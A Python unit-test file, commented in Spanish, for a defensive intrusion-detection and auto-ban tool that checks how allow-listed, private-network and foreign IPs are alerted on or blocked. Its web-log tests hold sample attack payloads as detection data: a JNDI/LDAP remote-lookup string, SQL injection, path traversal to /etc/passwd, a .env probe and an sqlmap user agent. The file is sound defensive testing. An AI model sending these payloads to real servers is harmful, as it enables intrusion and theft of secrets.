"""Las IP de `[allow] ips` avisan siempre, pero solo se bloquean ante un ataque claro; las redes protegidas (protect_private) nunca se bloquean."""
from __future__ import annotations

import contextlib
import unittest
import unittest.mock as mock

from helpers import Env, core
from sentinel import authwatch, intel as intel_mod, monitor, packets, weblogs

LISTA = "[allow]\nips = 203.0.113.0/24, 192.168.1.50\n"          # 203.0.113.x: de la lista; 192.168.1.50: de la lista y además de una red protegida
PERMITIDA, RED, A_LA_VEZ, AJENA = "203.0.113.9", "10.1.1.7", "192.168.1.50", "198.51.100.77"
MI_IP, PUERTA = "192.168.9.50", "192.168.9.1"           # la excepción fija: nunca de verdad este equipo ni su router, sean cuales sean en la máquina de pruebas
NOTA_CLARO = "se bloqueó aunque está en tu lista de IPs permitidas"
NOTA_CLAVE = "no se bloqueó: está en tu lista de IPs permitidas"
NOTA_RED = "no se bloqueó: es de una red protegida"
NOTA_FIJA = "no se bloquea nunca: es este equipo o su puerta de enlace"


class Base(unittest.TestCase):
    def setUp(self):
        self.e = Env(extra=LISTA)
        self.intel = intel_mod.Intel(self.e.cfg); self.intel.geo.mode = "off"
        self.banner = core.Banner(self.e.cfg, self.e.alerter, self.e.allow, self.intel)
        self.comandos = []
        # bloqueos de verdad (iptables falso): lo que se ejecuta queda anotado y nada toca el cortafuegos; la excepción fija usa una IP y una puerta de
        # mentira, para que la prueba no dependa de la red real de quien la corre
        self._ps = [mock.patch.object(core, "is_root", return_value=True), mock.patch.object(core.Banner, "backend", return_value="iptables"),
                    mock.patch.object(core, "mi_ip", return_value=MI_IP), mock.patch.object(core, "puerta_de_enlace", return_value=PUERTA),
                    mock.patch.object(core, "run", side_effect=lambda cmd, *a, **k: (self.comandos.append(cmd), (0, ""))[1])]
        for p in self._ps:
            p.start()

    def tearDown(self):
        for p in self._ps:
            p.stop()
        self.e.close()

    def msgs(self, kind, ip):
        return [x["msg"] for x in self.e.events() if x["kind"] == kind and ip in x["msg"]]

    def expediente(self, ip):
        return self.intel.store.get_ip(ip) is not None

    def firewall(self):
        return [c for c in self.comandos if c[:3] != ["ip", "-o", "addr"] and c[:2] != ["ifconfig", "-a"]]     # lo que no es consultar las direcciones propias (Linux y macOS)

    def bloqueada(self, ip):
        return ip in self.banner.bans


class AllowTests(Base):
    def test_separa_la_lista_del_usuario_de_las_redes_protegidas(self):
        a = self.e.allow
        self.assertTrue(a.red_protegida(RED)); self.assertFalse(a.en_lista(RED))
        self.assertTrue(a.en_lista(PERMITIDA)); self.assertFalse(a.red_protegida(PERMITIDA))
        self.assertTrue(a.red_protegida(A_LA_VEZ)); self.assertFalse(a.en_lista(A_LA_VEZ))          # en las dos: manda la red protegida
        self.assertFalse(a.red_protegida(AJENA) or a.en_lista(AJENA))
        self.assertTrue(a.ip_protected(PERMITIDA) and a.ip_protected(RED) and not a.ip_protected(AJENA))

    def test_sin_expediente(self):
        a = self.e.allow
        for kind in sorted(a.CLAROS | a.ESCANEOS):
            self.assertFalse(a.sin_expediente(PERMITIDA, kind), kind)          # una IP de la lista sí abre expediente
            self.assertFalse(a.sin_expediente(AJENA, kind)); self.assertFalse(a.sin_expediente(RED, kind)); self.assertFalse(a.sin_expediente(A_LA_VEZ, kind))
            self.assertTrue(a.sin_expediente("127.0.0.1", kind), kind)     # este mismo equipo, nunca
        a.expediente_local = False                                           # «[allow] expediente_red_local = no»
        for kind in sorted(a.CLAROS | a.ESCANEOS):
            self.assertTrue(a.sin_expediente(RED, kind), kind); self.assertFalse(a.sin_expediente(AJENA, kind), kind)
        a.expediente_local = True
        for kind in ("ssh_clave", "web_login", "web_404", "ping_masivo"):
            self.assertTrue(a.sin_expediente(PERMITIDA, kind), kind)           # contraseñas, 404 y pings: no
            self.assertFalse(a.sin_expediente(AJENA, kind)); self.assertTrue(a.sin_expediente(RED, kind))

    def test_los_escaneos_no_estan_entre_los_ataques_que_bloquean_desde_la_lista(self):
        a = self.e.allow
        self.assertFalse(a.CLAROS & a.ESCANEOS)
        self.assertEqual(a.CLAROS, {"senuelo", "web_rce", "web_sqli", "web_traversal", "web_secretos", "web_escaner"})

    def test_se_bloquea(self):
        a = self.e.allow
        self.assertFalse(a.se_bloquea(PERMITIDA)); self.assertTrue(a.se_bloquea(PERMITIDA, claro=True))
        self.assertFalse(a.se_bloquea(RED)); self.assertFalse(a.se_bloquea(RED, claro=True))
        self.assertFalse(a.se_bloquea(A_LA_VEZ, claro=True))
        self.assertTrue(a.se_bloquea(AJENA)); self.assertFalse(a.se_bloquea("no-es-una-ip", claro=True))

    def test_notas(self):
        a = self.e.allow
        self.assertIn(NOTA_CLAVE, a.nota_proteccion(PERMITIDA)); self.assertIn(NOTA_CLARO, a.nota_proteccion(PERMITIDA, claro=True))
        self.assertIn(NOTA_RED, a.nota_proteccion(RED, claro=True)); self.assertIn(NOTA_RED, a.nota_proteccion(A_LA_VEZ, claro=True))
        self.assertEqual(a.nota_proteccion(AJENA, claro=True), "")

    def test_este_equipo_y_su_router_nunca_se_bloquean_aunque_sean_un_ataque_claro(self):
        a = self.e.allow
        self.assertTrue(a.excepcion_fija(MI_IP)); self.assertTrue(a.excepcion_fija(PUERTA)); self.assertTrue(a.excepcion_fija("127.0.0.1"))
        self.assertFalse(a.excepcion_fija(AJENA)); self.assertFalse(a.excepcion_fija(RED))              # la red local sin más no es la excepción fija
        for ip in (MI_IP, PUERTA, "127.0.0.1"):
            self.assertFalse(a.se_bloquea(ip, claro=True), ip)
            self.assertIn(NOTA_FIJA, a.nota_proteccion(ip, claro=True), ip)

    def test_sin_protect_private_la_lista_sigue_funcionando(self):
        e = Env(extra="[allow]\nips = 10.9.9.9\n")
        try:
            cfg = e.cfg; cfg.set("ban", "protect_private", "no")
            a = core.Allow(cfg)
            self.assertFalse(a.red_protegida("10.9.9.9")); self.assertTrue(a.en_lista("10.9.9.9")); self.assertFalse(a.ip_protected("192.168.1.1"))
        finally:
            e.close()

    def test_bloqueo_manual_sigue_como_hoy(self):
        for ip in (PERMITIDA, RED, A_LA_VEZ):
            self.assertFalse(self.banner.ban(ip, "a mano", 3600, manual=True), ip)
            self.assertFalse(self.bloqueada(ip))
        self.assertTrue(self.banner.ban(AJENA, "a mano", 3600, manual=True)); self.assertTrue(self.bloqueada(AJENA))

    def test_bloqueo_automatico_no_claro_de_la_lista_se_rechaza(self):
        self.assertFalse(self.banner.ban(PERMITIDA, "contraseñas"))
        self.assertTrue(self.banner.ban(PERMITIDA, "escaneo", claro=True)); self.assertTrue(self.bloqueada(PERMITIDA))
        self.assertFalse(self.banner.ban(RED, "escaneo", claro=True)); self.assertFalse(self.bloqueada(RED))


class SinRedProtegidaTests(unittest.TestCase):
    """«[ban] protect_private = no»: la red local ya no es intocable, pero este equipo y su router siguen sin bloquearse nunca."""

    def setUp(self):
        self.e = Env(extra="protect_private = no\n")        # «extra» cae dentro del [ban] que ya trae la plantilla base (ver helpers.Env)
        self.comandos = []
        self._ps = [mock.patch.object(core, "is_root", return_value=True), mock.patch.object(core.Banner, "backend", return_value="iptables"),
                    mock.patch.object(core, "mi_ip", return_value=MI_IP), mock.patch.object(core, "puerta_de_enlace", return_value=PUERTA),
                    mock.patch.object(core, "run", side_effect=lambda cmd, *a, **k: (self.comandos.append(cmd), (0, ""))[1])]
        for p in self._ps:
            p.start()
        self.banner = core.Banner(self.e.cfg, self.e.alerter, self.e.allow)

    def tearDown(self):
        for p in self._ps:
            p.stop()
        self.e.close()

    def test_un_equipo_cualquiera_de_la_lan_se_bloquea_de_inmediato(self):
        a = self.e.allow
        self.assertFalse(a.red_protegida(RED))                                     # ya no hay red protegida
        self.assertTrue(a.se_bloquea(RED, claro=True))
        self.assertTrue(self.banner.ban(RED, "tocó el señuelo 5900", claro=True))
        self.assertAlmostEqual(self.banner.bans[RED]["until"] - core.now(), self.e.cfg.getint("ban", "ttl_seconds", fallback=86400), delta=2)    # 24 h, de inmediato

    def test_este_equipo_y_su_router_siguen_sin_bloquearse(self):
        a = self.e.allow
        for ip in (MI_IP, PUERTA, "127.0.0.1"):
            self.assertFalse(a.se_bloquea(ip, claro=True), ip)
            self.assertFalse(self.banner.ban(ip, "tocó el señuelo 5900", claro=True), ip)
        self.assertEqual(self.comandos, [])    # nunca se llegó a pedirle nada al cortafuegos


class CapturaTests(Base):
    TIPOS = ["escaneo_syn", "escaneo_sigiloso", "escaneo_udp", "fragmentacion", "inundacion_syn"]

    def vigilante(self):
        w = packets.PacketWatcher(self.e.cfg, self.e.alerter, self.e.allow, self.banner, self.intel); w.local = {"10.0.0.5"}
        return w

    def informe(self, ip, kind):
        self.vigilante()._report(ip, {"kind": kind, "n": 5, "detail": "prueba", "packets": []}, 1000.0)

    def test_cada_escaneo_de_la_captura_desde_la_lista_avisa_y_abre_expediente_sin_bloquear(self):
        """El origen de un escaneo o una inundación se puede falsificar: bloquearlo dejaría fuera al dueño."""
        for kind in self.TIPOS:
            with self.subTest(kind=kind):
                self.tearDown(); self.setUp()
                self.informe(PERMITIDA, kind)
                self.assertFalse(self.bloqueada(PERMITIDA)); self.assertTrue(self.expediente(PERMITIDA)); self.assertEqual(self.firewall(), [])
                m = self.msgs(kind, PERMITIDA); self.assertEqual(len(m), 1); self.assertIn(NOTA_CLAVE, m[0]); self.assertNotIn(NOTA_CLARO, m[0])

    def test_escaneo_de_una_ip_ajena_sigue_bloqueando(self):
        for kind in self.TIPOS:
            with self.subTest(kind=kind):
                self.tearDown(); self.setUp()
                self.informe(AJENA, kind)
                self.assertTrue(self.bloqueada(AJENA)); self.assertEqual(self.msgs(kind, AJENA)[0].count("bloque"), 0)

    def test_desde_la_red_protegida_avisa_y_anota_sin_bloquear(self):
        for ip in (RED, A_LA_VEZ):
            for kind in self.TIPOS:
                with self.subTest(ip=ip, kind=kind):
                    self.informe(ip, kind)
                    self.assertFalse(self.bloqueada(ip)); self.assertTrue(self.expediente(ip))
                    self.assertIn(NOTA_RED, self.msgs(kind, ip)[0]); self.assertNotIn(NOTA_CLARO, self.msgs(kind, ip)[0])

    def test_sin_bloqueo_configurado_la_nota_no_miente(self):
        if not self.e.cfg.has_section("packets"):
            self.e.cfg.add_section("packets")
        self.e.cfg.set("packets", "ban", "no")
        self.informe(PERMITIDA, "escaneo_syn")
        self.assertFalse(self.bloqueada(PERMITIDA)); self.assertIn(NOTA_CLAVE, self.msgs("escaneo_syn", PERMITIDA)[0])

    def test_un_barrido_de_pings_no_es_un_ataque_claro(self):
        self.informe(PERMITIDA, "ping_masivo")
        self.assertFalse(self.bloqueada(PERMITIDA)); self.assertFalse(self.expediente(PERMITIDA)); self.assertIn(NOTA_CLAVE, self.msgs("ping_masivo", PERMITIDA)[0])

    def test_escaneo_real_con_paquetes_desde_la_lista(self):
        from test_intel import frame
        w = self.vigilante(); t = 1000.0
        for port in range(1, 25):
            w.handle(packets.parse_frame(frame(src=PERMITIDA, dst="10.0.0.5", dport=port)), t + port * 0.1)
        self.assertFalse(self.bloqueada(PERMITIDA)); self.assertTrue(self.expediente(PERMITIDA))


class AuthTests(Base):
    def setUp(self):
        super().setUp()
        self.a = authwatch.AuthWatch(self.e.cfg, self.e.alerter, self.e.allow, self.banner, self.intel)

    def escaneo(self, ip):
        for p in range(1, 15):
            self.a.handle("kernel", f"[UFW BLOCK] SRC={ip} DST=10.0.0.2 PROTO=TCP DPT={p}", 2000 + p, kernel=True)

    def test_escaneo_de_puertos_desde_la_lista_avisa_y_abre_expediente_sin_bloquear(self):
        self.escaneo(PERMITIDA)
        self.assertFalse(self.bloqueada(PERMITIDA)); self.assertTrue(self.expediente(PERMITIDA)); self.assertEqual(self.firewall(), [])
        m = self.msgs("escaneo_de_puertos", PERMITIDA)[0]; self.assertIn(NOTA_CLAVE, m); self.assertNotIn(NOTA_CLARO, m)

    def test_escaneo_de_una_ip_ajena_sigue_bloqueando(self):
        self.escaneo(AJENA)
        self.assertTrue(self.bloqueada(AJENA)); self.assertEqual(self.msgs("escaneo_de_puertos", AJENA)[0].count("bloque"), 0)

    def test_escaneo_desde_la_red_protegida_no_bloquea(self):
        for ip in (RED, A_LA_VEZ):
            self.escaneo(ip)
            self.assertFalse(self.bloqueada(ip)); self.assertTrue(self.expediente(ip)); self.assertIn(NOTA_RED, self.msgs("escaneo_de_puertos", ip)[0])

    def test_contrasenas_fallidas_desde_la_lista_avisan_y_no_bloquean(self):
        lineas = {"ssh_clave": "Failed password for ana from {ip} port 4000 ssh2", "ssh_usuario_invalido": "Invalid user admin from {ip} port 4000",
                  "root": "Failed password for root from {ip} port 4000 ssh2"}
        for nombre, linea in lineas.items():
            with self.subTest(caso=nombre):
                for i in range(6):
                    self.a.handle("sshd", linea.format(ip=PERMITIDA), 1000 + i)
                self.assertFalse(self.bloqueada(PERMITIDA)); self.assertFalse(self.expediente(PERMITIDA))
                m = self.msgs("fuerza_bruta", PERMITIDA); self.assertTrue(m); self.assertIn(NOTA_CLAVE, m[-1]); self.assertNotIn(NOTA_CLARO, m[-1])
                self.assertNotIn("bloqueada", [x["kind"] for x in self.e.events() if PERMITIDA in x["msg"]])
                self.a.fails.clear()

    def test_contrasenas_fallidas_desde_la_red_protegida_nunca_bloquean(self):
        for ip in (RED, A_LA_VEZ):
            for i in range(6):
                self.a.handle("sshd", f"Failed password for ana from {ip} port 4000 ssh2", 1000 + i)
            self.assertFalse(self.bloqueada(ip)); self.assertIn(NOTA_RED, self.msgs("fuerza_bruta", ip)[-1])

    def test_ip_ajena_sigue_bloqueandose_por_contrasenas(self):
        for i in range(6):
            self.a.handle("sshd", f"Failed password for ana from {AJENA} port 4000 ssh2", 1000 + i)
        self.assertTrue(self.bloqueada(AJENA)); self.assertEqual(self.msgs("fuerza_bruta", AJENA)[-1].count("(no se bloqueó"), 0)


class WebTests(Base):
    CLAROS = {"web_rce": "/?x=${jndi:ldap://x/a}", "web_sqli": "/a?id=1%20union%20select%201", "web_traversal": "/d?f=../../../../etc/passwd", "web_secretos": "/.env"}

    def setUp(self):
        super().setUp()
        self.w = weblogs.WebWatch(self.e.cfg, self.e.alerter, self.e.allow, self.banner, self.intel)

    def linea(self, ip, req, status=404, ua="Mozilla/5.0"):
        return f'{ip} - - [01/Nov/2026:15:00:00 -0300] "GET {req} HTTP/1.1" {status} 512 "-" "{ua}"'

    def golpear(self, ip, req, veces=40, ua="Mozilla/5.0", status=404, quien=None):
        disparos = []
        for i in range(veces):
            disparos += self.w.feed(self.linea(ip, req.replace("{i}", str(i)), status, ua), 1000.0 + i)
        return disparos

    def test_cada_ataque_web_claro_desde_la_lista_bloquea_y_abre_expediente(self):
        casos = dict(self.CLAROS); casos["web_escaner"] = "/"
        for kind, req in casos.items():
            with self.subTest(kind=kind):
                self.tearDown(); self.setUp()
                self.assertIn(kind, self.golpear(PERMITIDA, req, ua="sqlmap/1.7" if kind == "web_escaner" else "Mozilla/5.0"))
                self.assertTrue(self.bloqueada(PERMITIDA)); self.assertTrue(self.expediente(PERMITIDA))
                self.assertIn(NOTA_CLARO, self.msgs(kind, PERMITIDA)[0])

    def test_desde_la_red_protegida_anota_pero_nunca_bloquea(self):
        for ip in (RED, A_LA_VEZ):
            for kind, req in self.CLAROS.items():
                with self.subTest(ip=ip, kind=kind):
                    self.assertIn(kind, self.golpear(ip, req))
                    self.assertFalse(self.bloqueada(ip)); self.assertTrue(self.expediente(ip)); self.assertIn(NOTA_RED, self.msgs(kind, ip)[0])
            self.w.fired.clear()

    def test_fuerza_bruta_de_login_y_rafaga_de_404_desde_la_lista_solo_avisan(self):
        self.assertIn("web_login", self._login())
        self.assertFalse(self.bloqueada(PERMITIDA)); self.assertFalse(self.expediente(PERMITIDA)); self.assertIn(NOTA_CLAVE, self.msgs("web_login", PERMITIDA)[0])
        self.assertIn("web_404", self.golpear(PERMITIDA, "/nada{i}"))
        self.assertFalse(self.bloqueada(PERMITIDA)); self.assertIn(NOTA_CLAVE, self.msgs("web_404", PERMITIDA)[0])

    def _login(self):
        disparos = []
        for i in range(40):
            disparos += self.w.feed(f'{PERMITIDA} - - [01/Nov/2026:15:00:00 -0300] "POST /wp-login.php HTTP/1.1" 200 512 "-" "Mozilla/5.0"', 1000.0 + i)
        return disparos

    def test_ip_ajena_sigue_bloqueandose_sin_nota(self):
        self.assertIn("web_rce", self.golpear(AJENA, self.CLAROS["web_rce"]))
        self.assertTrue(self.bloqueada(AJENA)); self.assertEqual(self.msgs("web_rce", AJENA)[0].count("bloque"), 0)

    def test_a_traves_de_un_proxy_sin_declarar_no_se_bloquea_y_la_nota_no_miente(self):
        e = Env(extra=LISTA)
        try:
            w = weblogs.WebWatch(e.cfg, e.alerter, e.allow, self.banner, self.intel)
            w.feed(f'127.0.0.1 - - [01/Nov/2026:15:00:00 -0300] "GET /?x=${{jndi:ldap://x/a}} HTTP/1.1" 400 5 "-" "Mozilla/5.0" "{PERMITIDA}"', 1000.0)
            self.assertFalse(self.bloqueada(PERMITIDA))
            m = [x["msg"] for x in e.events() if x["kind"] == "web_rce"]
            self.assertTrue(m); self.assertNotIn(NOTA_CLARO, m[0]); self.assertIn(NOTA_CLAVE, m[0])
        finally:
            e.close()


class SenueloTests(Base):
    def monitor(self):
        m = monitor.Monitor(self.e.cfg)
        m.banner = self.banner; m.intel = self.intel
        return m

    def test_tocar_un_senuelo_desde_la_lista_bloquea_y_abre_expediente(self):
        self.monitor().on_decoy({"ip": PERMITIDA, "port": 2323, "preview": "root"})
        self.assertTrue(self.bloqueada(PERMITIDA)); self.assertTrue(self.expediente(PERMITIDA))
        self.assertIn(NOTA_CLARO, self.msgs("toque", PERMITIDA)[0])

    def test_tocar_un_senuelo_desde_la_red_protegida_avisa_sin_bloquear(self):
        m = self.monitor()
        for ip in (RED, A_LA_VEZ):
            m.on_decoy({"ip": ip, "port": 2323, "preview": ""})
            self.assertFalse(self.bloqueada(ip)); self.assertTrue(self.expediente(ip)); self.assertIn(NOTA_RED, self.msgs("toque", ip)[0])


class GeoTests(Base):
    def test_una_ip_de_la_lista_no_se_etiqueta_como_red_local(self):
        self.assertEqual(self.intel.geo.lookup(RED)["country"], "Red local")
        self.assertNotEqual(self.intel.geo.lookup(PERMITIDA, network=False).get("country"), "Red local")


if __name__ == "__main__":
    unittest.main()
